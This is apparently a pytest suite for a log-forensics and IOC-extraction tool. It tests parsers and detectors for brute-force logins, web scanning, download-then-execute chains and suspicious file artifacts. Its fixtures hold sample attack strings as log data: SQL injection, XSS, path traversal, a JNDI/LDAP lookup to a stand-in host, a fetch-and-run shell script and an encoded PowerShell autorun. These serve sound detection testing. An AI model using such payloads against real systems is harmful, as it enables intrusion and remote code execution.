"""Round 5 Forensics/IR lane tests (provided artifacts/logs only, offline)."""
from __future__ import annotations

import json
from datetime import datetime, timezone

from app.models import RipReport, RipperSettings, Severity


def kinds(findings):
    return {f.metadata.get("kind") for f in findings}


# ---------------------------------------------------------------- timestamps
def test_parse_timestamp_formats_normalize_utc():
    from app.forensics import parse_timestamp

    assert parse_timestamp("2026-01-05T12:00:00Z") == datetime(2026, 1, 5, 12, tzinfo=timezone.utc)
    assert parse_timestamp("2026-01-05T17:30:00+05:30") == datetime(2026, 1, 5, 12, tzinfo=timezone.utc)
    assert parse_timestamp("2026-01-05 12:00:00.500") == datetime(2026, 1, 5, 12, 0, 0, 500000, tzinfo=timezone.utc)
    assert parse_timestamp("[10/Oct/2000:13:55:36 -0700]") == datetime(2000, 10, 10, 20, 55, 36, tzinfo=timezone.utc)
    assert parse_timestamp("Jan  5 12:00:01", default_year=2026) == datetime(2026, 1, 5, 12, 0, 1, tzinfo=timezone.utc)
    assert parse_timestamp(1767614400) == datetime(2026, 1, 5, 12, tzinfo=timezone.utc)
    assert parse_timestamp(1767614400000) == datetime(2026, 1, 5, 12, tzinfo=timezone.utc)
    assert parse_timestamp("Mon, 05 Jan 2026 12:00:00 GMT") == datetime(2026, 1, 5, 12, tzinfo=timezone.utc)
    assert parse_timestamp("not a time") is None
    assert parse_timestamp("") is None
    assert parse_timestamp(None) is None


def test_redact_text_secrets_and_pii_bounded():
    from app.forensics import redact_text

    out = redact_text(
        "password=hunter2secret token: abcdefghijklmnop "
        "Authorization: Bearer eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxIn0.signaturepart "
        "mail alice.smith@corp.example.org cookie=sessionid=zzz999888777 "
        "https://user:p4ssw0rdvalue@host.invalid/x?api_key=KEYVALUE123456")
    for secret in ("hunter2secret", "abcdefghijklmnop", "alice.smith",
                   "zzz999888777", "p4ssw0rdvalue", "KEYVALUE123456",
                   "eyJhbGciOiJIUzI1NiJ9"):
        assert secret not in out
    assert len(redact_text("x" * 5000)) <= 260


# ------------------------------------------------------------------- parsing
AUTH_LOG = """\
Jan  5 10:00:01 host sshd[101]: Failed password for alice from 203.0.113.9 port 51001 ssh2
Jan  5 10:00:20 host sshd[102]: Failed password for invalid user admin from 203.0.113.9 port 51002 ssh2
Jan  5 10:01:00 host sshd[103]: Accepted password for alice from 198.51.100.4 port 51003 ssh2
Jan  5 10:02:00 host sudo: alice : TTY=pts/0 ; PWD=/home/alice ; USER=root ; COMMAND=/bin/bash
"""


def test_parse_auth_and_sudo_lines():
    from app.forensics import parse_log_lines

    events = parse_log_lines(AUTH_LOG.splitlines(), source="auth.log", default_year=2026)
    assert [e.kind for e in events] == [
        "auth_failure", "auth_failure", "auth_success", "sudo"]
    assert events[0].actor == "alice" and events[0].src_ip == "203.0.113.9"
    assert events[1].fields.get("invalid_user") is True
    assert events[3].fields.get("target_user") == "root"
    assert events[0].ts == datetime(2026, 1, 5, 10, 0, 1, tzinfo=timezone.utc)
    assert events[0].to_dict()["ts"].endswith("Z")


WEB_LOG = (
    '203.0.113.50 - - [05/Jan/2026:10:00:00 +0000] "GET /.env HTTP/1.1" 404 153 '
    '"-" "sqlmap/1.8"\n'
    '198.51.100.7 - frank [05/Jan/2026:10:01:00 +0000] "GET /index.html HTTP/1.1" 200 2326 '
    '"https://example.com/" "Mozilla/5.0"\n'
)


def test_parse_combined_web_log():
    from app.forensics import parse_log_lines

    events = parse_log_lines(WEB_LOG.splitlines(), source="access.log")
    assert events[0].kind == "web_request"
    assert events[0].src_ip == "203.0.113.50"
    assert events[0].fields["path"] == "/.env"
    assert events[0].fields["status"] == 404
    assert events[0].fields["user_agent"] == "sqlmap/1.8"
    assert events[1].actor == "frank"


def test_parse_json_and_syslog_and_kv_lines():
    from app.forensics import parse_log_lines

    lines = [
        json.dumps({"ts": "2026-01-05T12:00:00+02:00", "event": "login_failed",
                    "user": "bob", "src_ip": "203.0.113.8", "country": "DE",
                    "lat": 52.52, "lon": 13.405, "password": "should-not-survive"}),
        "Jan  5 12:05:00 host cron[9]: job finished ok",
        "2026-01-05T12:06:00Z level=info msg=download_complete user=carol file=/tmp/a.sh",
        "garbage line with no structure",
    ]
    events = parse_log_lines(lines, source="mixed", default_year=2026)
    assert events[0].kind == "auth_failure" and events[0].actor == "bob"
    assert events[0].ts == datetime(2026, 1, 5, 10, tzinfo=timezone.utc)
    assert events[0].fields["country"] == "DE"
    assert "should-not-survive" not in json.dumps([e.to_dict() for e in events])
    assert events[1].kind in ("syslog", "generic")
    assert events[2].kind == "download"
    assert events[3].ts is None


# ----------------------------------------------------------------------- IOC
def test_ioc_extraction_all_types_defang_dedupe():
    from app.forensics import extract_iocs

    text = "\n".join([
        "beacon hxxps://evil[.]example-c2[.]net/payload?id=1 from 203.0.113.66",
        "again evil.example-c2.net and 203.0.113.66 and 203.0.113.66",
        "hashes d41d8cd98f00b204e9800998ecf8427e "
        "da39a3ee5e6b4b0d3255bfef95601890afd80709 "
        "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855",
        r"drop C:\Users\Public\upd.exe and /tmp/.cache/run.sh mail bob@bad-domain.io",
        r"reg HKLM\Software\Microsoft\Windows\CurrentVersion\Run\Updater mutex Global\upd-mtx-42",
        "ipv6 2001:db8::1 seen",
    ])
    iocs = extract_iocs(text)
    by = {(i.type, i.value) for i in iocs}
    assert ("url", "https://evil.example-c2.net/payload?id=1") in by
    assert ("domain", "evil.example-c2.net") in by
    assert ("ipv4", "203.0.113.66") in by
    assert ("md5", "d41d8cd98f00b204e9800998ecf8427e") in by
    assert ("sha1", "da39a3ee5e6b4b0d3255bfef95601890afd80709") in by
    assert ("sha256", "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855") in by
    assert any(t == "filepath" and "upd.exe" in v for t, v in by)
    assert any(t == "filepath" and v.endswith("run.sh") for t, v in by)
    assert any(t == "registry_key" and "CurrentVersion" in v for t, v in by)
    assert any(t == "mutex" for t, v in by)
    assert ("ipv6", "2001:db8::1") in by
    ip = [i for i in iocs if i.type == "ipv4"][0]
    assert ip.count == 3 and ip.contexts
    url = [i for i in iocs if i.type == "url"][0]
    assert url.defanged is True
    # email PII: local part masked, domain retained, fingerprint present
    email = [i for i in iocs if i.type == "email"][0]
    assert "bob@" not in email.value and email.value.endswith("@bad-domain.io")
    assert email.fingerprint


def test_ioc_allowlist_suppression_and_negatives():
    from app.forensics import extract_iocs

    text = ("internal 192.168.1.10 and 10.0.0.5 and 127.0.0.1 visit example.com "
            "www.example.org localhost version 1.2.3 file report.pdf style.css "
            "known good 198.51.100.99")
    iocs = extract_iocs(text, allowlist=["198.51.100.99"])
    values = {i.value for i in iocs}
    assert not ({"192.168.1.10", "10.0.0.5", "127.0.0.1", "example.com",
                 "www.example.org", "198.51.100.99", "report.pdf"} & values)
    assert extract_iocs("nothing to see here, just prose.") == []
    # private IPs available on request, marked lower confidence
    priv = extract_iocs("host 192.168.1.10", include_private=True)
    assert priv and priv[0].value == "192.168.1.10"


def test_refang():
    from app.forensics import refang

    assert refang("hxxp://a[.]b(.)com/x") == "http://a.b.com/x"
    assert refang("user[@]host[dot]net") == "user@host.net"


# ---------------------------------------------------------------------- auth
def _auth_lines(failures=6, success=True):
    lines = []
    for i in range(failures):
        lines.append(
            f"2026-01-05T10:{i:02d}:00Z host sshd[1]: Failed password for alice "
            f"from 203.0.113.9 port 5000{i} ssh2")
    if success:
        lines.append(
            "2026-01-05T10:07:00Z host sshd[1]: Accepted password for alice "
            "from 203.0.113.9 port 50009 ssh2")
    return lines


def test_auth_burst_and_success_after_failures():
    from app.forensics import analyze_auth, parse_log_lines

    findings = analyze_auth(parse_log_lines(_auth_lines(), source="auth"))
    assert "auth-failure-burst" in kinds(findings)
    assert "auth-success-after-failures" in kinds(findings)
    assert all(f.tier == "observed" for f in findings)
    assert all(f.category == "forensics" for f in findings)


def test_auth_negative_fixture_silent():
    from app.forensics import analyze_auth, parse_log_lines

    lines = [
        "2026-01-05T09:00:00Z host sshd[1]: Accepted publickey for alice from 198.51.100.4 port 22 ssh2",
        "2026-01-05T09:05:00Z host sshd[1]: Failed password for alice from 198.51.100.4 port 22 ssh2",
        "2026-01-05T09:06:00Z host sshd[1]: Accepted password for alice from 198.51.100.4 port 22 ssh2",
        "2026-01-05T09:10:00Z host sudo: alice : TTY=pts/0 ; USER=root ; COMMAND=/usr/bin/systemctl restart nginx",
    ]
    assert analyze_auth(parse_log_lines(lines, source="auth")) == []


def test_auth_impossible_velocity_and_country_hop():
    from app.forensics import analyze_auth, parse_log_lines

    lines = [
        json.dumps({"ts": "2026-01-05T10:00:00Z", "event": "login_success",
                    "user": "dave", "src_ip": "203.0.113.1", "country": "DE",
                    "city": "Berlin", "lat": 52.52, "lon": 13.405}),
        json.dumps({"ts": "2026-01-05T10:30:00Z", "event": "login_success",
                    "user": "dave", "src_ip": "198.51.100.2", "country": "US",
                    "city": "New York", "lat": 40.71, "lon": -74.0}),
        json.dumps({"ts": "2026-01-05T18:00:00Z", "event": "login_success",
                    "user": "erin", "src_ip": "203.0.113.3", "country": "DE"}),
        json.dumps({"ts": "2026-01-05T18:20:00Z", "event": "login_success",
                    "user": "erin", "src_ip": "198.51.100.5", "country": "JP"}),
    ]
    findings = analyze_auth(parse_log_lines(lines, source="idp"))
    assert "impossible-travel" in kinds(findings)
    assert "rapid-country-change" in kinds(findings)


def test_auth_root_login_and_sudo_shell_and_user_probing():
    from app.forensics import analyze_auth, parse_log_lines

    lines = [
        "2026-01-05T10:00:00Z host sshd[1]: Accepted password for root from 203.0.113.9 port 22 ssh2",
        "2026-01-05T10:01:00Z host sudo: mallory : TTY=pts/1 ; USER=root ; COMMAND=/bin/bash",
    ] + [
        f"2026-01-05T10:0{i}:30Z host sshd[1]: Failed password for invalid user user{i} "
        f"from 203.0.113.77 port 22 ssh2" for i in range(2, 8)
    ]
    found = kinds(analyze_auth(parse_log_lines(lines, source="auth")))
    assert "root-remote-login" in found
    assert "sudo-shell" in found
    assert "invalid-user-probing" in found


# ----------------------------------------------------------------------- web
def test_web_scanner_traversal_injection_ua():
    from app.forensics import analyze_web, parse_log_lines

    lines = [
        '203.0.113.50 - - [05/Jan/2026:10:00:00 +0000] "GET /.git/config HTTP/1.1" 200 100 "-" "Mozilla/5.0"',
        '203.0.113.50 - - [05/Jan/2026:10:00:10 +0000] "GET /../../etc/passwd HTTP/1.1" 400 10 "-" "curl/8.0"',
        '203.0.113.51 - - [05/Jan/2026:10:00:20 +0000] "GET /item?id=1%20UNION%20SELECT%20password%20FROM%20users HTTP/1.1" 500 10 "-" "sqlmap/1.8"',
        '203.0.113.52 - - [05/Jan/2026:10:00:30 +0000] "GET /search?q=%3Cscript%3Ealert(1)%3C/script%3E HTTP/1.1" 200 10 "-" ""',
        '203.0.113.53 - - [05/Jan/2026:10:00:40 +0000] "GET /x?x=${jndi:ldap://bad.invalid/a} HTTP/1.1" 200 10 "-" "Mozilla/5.0"',
    ]
    findings = analyze_web(parse_log_lines(lines, source="access"))
    found = kinds(findings)
    assert "web-scanner-path" in found
    assert "web-traversal-pattern" in found
    assert "web-injection-pattern" in found
    assert "web-scanner-user-agent" in found
    assert "web-empty-user-agent" in found
    assert all(f.tier == "observed" for f in findings)


def test_web_status_anomalies_and_404_scan():
    from app.forensics import analyze_web, parse_log_lines

    lines = []
    for i in range(25):
        lines.append(
            f'203.0.113.60 - - [05/Jan/2026:10:{i:02d}:00 +0000] '
            f'"GET /probe{i} HTTP/1.1" 404 10 "-" "Mozilla/5.0"')
    for i in range(12):
        lines.append(
            f'198.51.100.60 - - [05/Jan/2026:11:{i:02d}:00 +0000] '
            f'"GET /api HTTP/1.1" 503 10 "-" "Mozilla/5.0"')
    found = kinds(analyze_web(parse_log_lines(lines, source="access")))
    assert "web-404-scan" in found
    assert "web-5xx-burst" in found


def test_web_negative_fixture_silent():
    from app.forensics import analyze_web, parse_log_lines

    lines = [
        '198.51.100.7 - frank [05/Jan/2026:10:01:00 +0000] "GET /index.html HTTP/1.1" 200 2326 "-" "Mozilla/5.0 (X11; Linux x86_64)"',
        '198.51.100.7 - frank [05/Jan/2026:10:02:00 +0000] "GET /about HTTP/1.1" 200 1000 "-" "Mozilla/5.0 (X11; Linux x86_64)"',
        '198.51.100.7 - - [05/Jan/2026:10:03:00 +0000] "GET /missing HTTP/1.1" 404 100 "-" "Mozilla/5.0"',
    ]
    assert analyze_web(parse_log_lines(lines, source="access")) == []


# ------------------------------------------------------------------ timeline
def test_timeline_sort_gap_burst_first_last():
    from app.forensics import build_timeline, parse_log_lines

    lines = _auth_lines(failures=6, success=False) + [
        "2026-01-06T22:00:00Z host sshd[1]: Accepted password for alice from 198.51.100.4 port 22 ssh2",
    ]
    events = parse_log_lines(list(reversed(lines)), source="auth")
    tl = build_timeline(events, gap_seconds=3600, burst_count=5, burst_window_seconds=600)
    stamps = [e["ts"] for e in tl["events"]]
    assert stamps == sorted(stamps)
    assert tl["gaps"] and tl["gaps"][0]["seconds"] > 3600
    assert tl["bursts"] and tl["bursts"][0]["count"] >= 5
    alice = tl["actors"]["alice"]
    assert alice["first_seen"] < alice["last_seen"] and alice["count"] == 7
    assert tl["sources"]["203.0.113.9"]["count"] == 6


def test_correlate_download_exec_and_scanner_then_login():
    from app.forensics import correlate_events, parse_log_lines

    lines = [
        json.dumps({"ts": "2026-01-05T10:00:00Z", "event": "download",
                    "user": "carol", "host": "ws1", "file": "/tmp/upd.sh",
                    "url": "https://bad.invalid/upd.sh"}),
        json.dumps({"ts": "2026-01-05T10:03:00Z", "event": "process_start",
                    "user": "carol", "host": "ws1", "command": "bash /tmp/upd.sh"}),
        '203.0.113.50 - - [05/Jan/2026:10:00:00 +0000] "GET /.env HTTP/1.1" 404 10 "-" "sqlmap/1.8"',
        "2026-01-05T10:10:00Z host sshd[1]: Accepted password for alice from 203.0.113.50 port 22 ssh2",
        json.dumps({"ts": "2026-01-05T20:00:00Z", "event": "download",
                    "user": "dan", "host": "ws2", "file": "/tmp/late.sh"}),
        json.dumps({"ts": "2026-01-05T23:00:00Z", "event": "process_start",
                    "user": "dan", "host": "ws2", "command": "bash /tmp/late.sh"}),
    ]
    findings = correlate_events(parse_log_lines(lines, source="mixed"))
    found = kinds(findings)
    assert "download-then-exec" in found
    assert "scanner-then-auth-success" in found
    # the 3h-later pair is outside the default window: exactly one download-exec
    assert sum(1 for f in findings
               if f.metadata.get("kind") == "download-then-exec") == 1


# ----------------------------------------------------------------- artifacts
def test_artifact_inventory_findings():
    from app.forensics import analyze_artifacts

    listing = [
        {"path": r"C:\Users\alice\Downloads\invoice.pdf.exe", "size": 40960,
         "mtime": "2026-01-05T10:00:00Z", "ctime": "2026-01-05T10:00:05Z"},
        {"path": r"C:\Users\Public\svchost.exe", "size": 8192,
         "mtime": "2020-01-01T00:00:00Z", "ctime": "2026-01-05T10:00:00Z"},
        {"path": "/tmp/.hidden/run.sh", "size": 100,
         "mtime": "2026-01-05T10:00:00Z", "ctime": "2026-01-05T10:00:01Z"},
        {"path": r"C:\Users\alice\notes.txt:hidden.exe", "size": 10},
        {"path": "/home/alice/report\u202egnp.exe", "size": 10},
        {"path": r"C:\Windows\System32\svchost.exe", "size": 50000,
         "mtime": "2025-06-01T00:00:00Z", "ctime": "2025-06-01T00:00:10Z"},
        {"path": "/home/alice/Documents/report.pdf", "size": 1234,
         "mtime": "2026-01-04T10:00:00Z", "ctime": "2026-01-04T10:00:05Z"},
    ]
    autoruns = [
        {"name": "Updater", "location": r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run",
         "command": r"C:\Users\alice\AppData\Local\Temp\upd.ps1"},
        {"name": "OneDrive", "location": r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run",
         "command": r'"C:\Program Files\Microsoft OneDrive\OneDrive.exe" /background'},
    ]
    findings = analyze_artifacts(listing, autoruns=autoruns)
    found = kinds(findings)
    assert "artifact-double-extension" in found
    assert "artifact-masquerade-name" in found
    assert "artifact-timestomp-indicator" in found
    assert "artifact-ads-name" in found
    assert "artifact-unicode-spoof-name" in found
    assert "artifact-suspicious-location" in found
    assert "autorun-user-writable" in found
    # clean system binary + document + Program Files autorun stay silent
    flagged = " ".join(f.file_path for f in findings)
    assert "System32" not in flagged and "report.pdf" not in flagged
    assert "OneDrive" not in flagged
    assert all(f.tier == "observed" for f in findings)


def test_artifact_negative_and_text_listing():
    from app.forensics import analyze_artifacts

    assert analyze_artifacts([
        {"path": "/usr/bin/python3", "size": 100,
         "mtime": "2025-01-01T00:00:00Z", "ctime": "2025-01-01T00:00:05Z"},
        {"path": "/home/alice/notes.txt", "size": 10},
    ]) == []
    findings = analyze_artifacts(
        "-rwxr-xr-x 1 alice alice 4096 Jan  5 10:00 /tmp/dropper.elf\n"
        "-rw-r--r-- 1 alice alice 100 Jan  5 10:01 /home/alice/readme.txt\n")
    assert "artifact-suspicious-location" in kinds(findings)


# -------------------------------------------------------------- orchestration
def test_analyze_forensics_end_to_end_redacted():
    from app.forensics import analyze_forensics

    data = {
        "logs": {"auth.log": "\n".join(_auth_lines()) +
                 "\n2026-01-05T10:08:00Z host app[1]: token=supersecretvalue123 for alice"},
        "artifacts": [{"path": "/tmp/x.exe", "size": 10}],
        "allowlist": ["203.0.113.9"],
    }
    result = analyze_forensics(data, default_year=2026)
    assert result.findings
    assert result.summary["events"] >= 8
    assert result.timeline["events"]
    blob = json.dumps(result.to_dict())
    assert "supersecretvalue123" not in blob
    # allowlisted IP suppressed from IOC list (still in findings evidence as actor source)
    assert all(i.value != "203.0.113.9" for i in result.iocs)
    scan = result.to_scan_result()
    assert scan.scanner_name == "forensics"
    assert scan.metadata["summary"]["findings"] == len(result.findings)
    assert all(f.tier == "observed" for f in scan.findings)


def test_analyze_forensics_clean_input_silent():
    from app.forensics import analyze_forensics

    result = analyze_forensics({"logs": {"app.log": [
        "2026-01-05T10:00:00Z host app[1]: started ok",
        "2026-01-05T10:01:00Z host app[1]: request served in 12ms",
    ]}})
    assert result.findings == []
    assert result.summary["events"] == 2


def test_forensics_paths_and_scanner_and_cli(tmp_path, capsys):
    from app.cli import build_parser, run_cli
    from app.forensics import ForensicsScanner, analyze_forensics_paths

    log = tmp_path / "auth.log"
    log.write_text("\n".join(_auth_lines()) + "\n", encoding="utf-8")
    bundle = tmp_path / "bundle.json"
    bundle.write_text(json.dumps({
        "artifacts": [{"path": r"C:\Users\Public\a.pdf.scr", "size": 5}],
        "events": [{"ts": "2026-01-05T11:00:00Z", "event": "login_success",
                    "user": "root", "src_ip": "203.0.113.200"}],
    }), encoding="utf-8")

    result = analyze_forensics_paths([str(log), str(bundle)])
    assert "auth-failure-burst" in kinds(result.findings)
    assert "artifact-double-extension" in kinds(result.findings)

    settings = RipperSettings(url="", forensics_paths=[str(log)])
    scan = ForensicsScanner(RipReport(url=""), settings).scan()
    assert scan.scanner_name == "forensics" and scan.findings
    assert settings.to_dict()["forensics_paths"] == [str(log)]

    opts = build_parser().parse_args(["--forensics", str(log), "--forensics", str(bundle)])
    assert opts.forensics_paths == [str(log), str(bundle)]

    out = tmp_path / "report.json"
    rc = run_cli(["--forensics", str(log), "--json", str(out), "--quiet"])
    assert rc in (0, 2)
    doc = json.loads(out.read_text(encoding="utf-8"))
    assert doc["forensics"]["summary"]["events"] >= 7
    assert any(s["scanner_name"] == "forensics" for s in doc["scans"])
    assert all(f["tier"] == "observed"
               for s in doc["scans"] for f in s["findings"])


def test_universal_input_forensics_lane():
    from app.universal import run_universal_lanes

    settings = RipperSettings(url="", mode="audit")
    import tempfile, os
    payload = {"forensics": {"logs": {"auth.log": "\n".join(_auth_lines())}}}
    with tempfile.NamedTemporaryFile("w", suffix=".json", delete=False) as fh:
        json.dump(payload, fh)
        path = fh.name
    try:
        settings.universal_input_file = path
        out = run_universal_lanes(settings)
    finally:
        os.unlink(path)
    names = [r.scanner_name for r in out["scan_results"]]
    assert "forensics" in names
    assert out["tiers"]["observed"] >= 1


def test_severity_sanity():
    from app.forensics import analyze_auth, parse_log_lines

    findings = analyze_auth(parse_log_lines(_auth_lines(failures=25), source="a"))
    burst = [f for f in findings if f.metadata.get("kind") == "auth-failure-burst"]
    assert burst and burst[0].severity in (Severity.HIGH, Severity.CRITICAL)


def test_pam_failure_and_common_log_no_ua_fp():
    from app.forensics import analyze_web, parse_log_lines

    pam = parse_log_lines([
        "Jan  5 10:00:01 host sshd[1]: pam_unix(sshd:auth): authentication "
        "failure; logname= uid=0 euid=0 tty=ssh ruser= rhost=203.0.113.9 "
        "user=alice"], default_year=2026)
    assert pam[0].kind == "auth_failure"
    assert pam[0].actor == "alice" and pam[0].src_ip == "203.0.113.9"
    common = parse_log_lines([
        '198.51.100.7 - - [05/Jan/2026:10:01:00 +0000] '
        '"GET /index.html HTTP/1.1" 200 2326'])
    assert analyze_web(common) == []   # no UA field != empty UA


def test_autorun_encoded_command():
    from app.forensics import analyze_artifacts

    findings = analyze_artifacts([], autoruns=[
        {"name": "X", "location": r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run",
         "command": "powershell -EncodedCommand aQBmAA=="}])
    assert "autorun-suspicious-command" in kinds(findings)
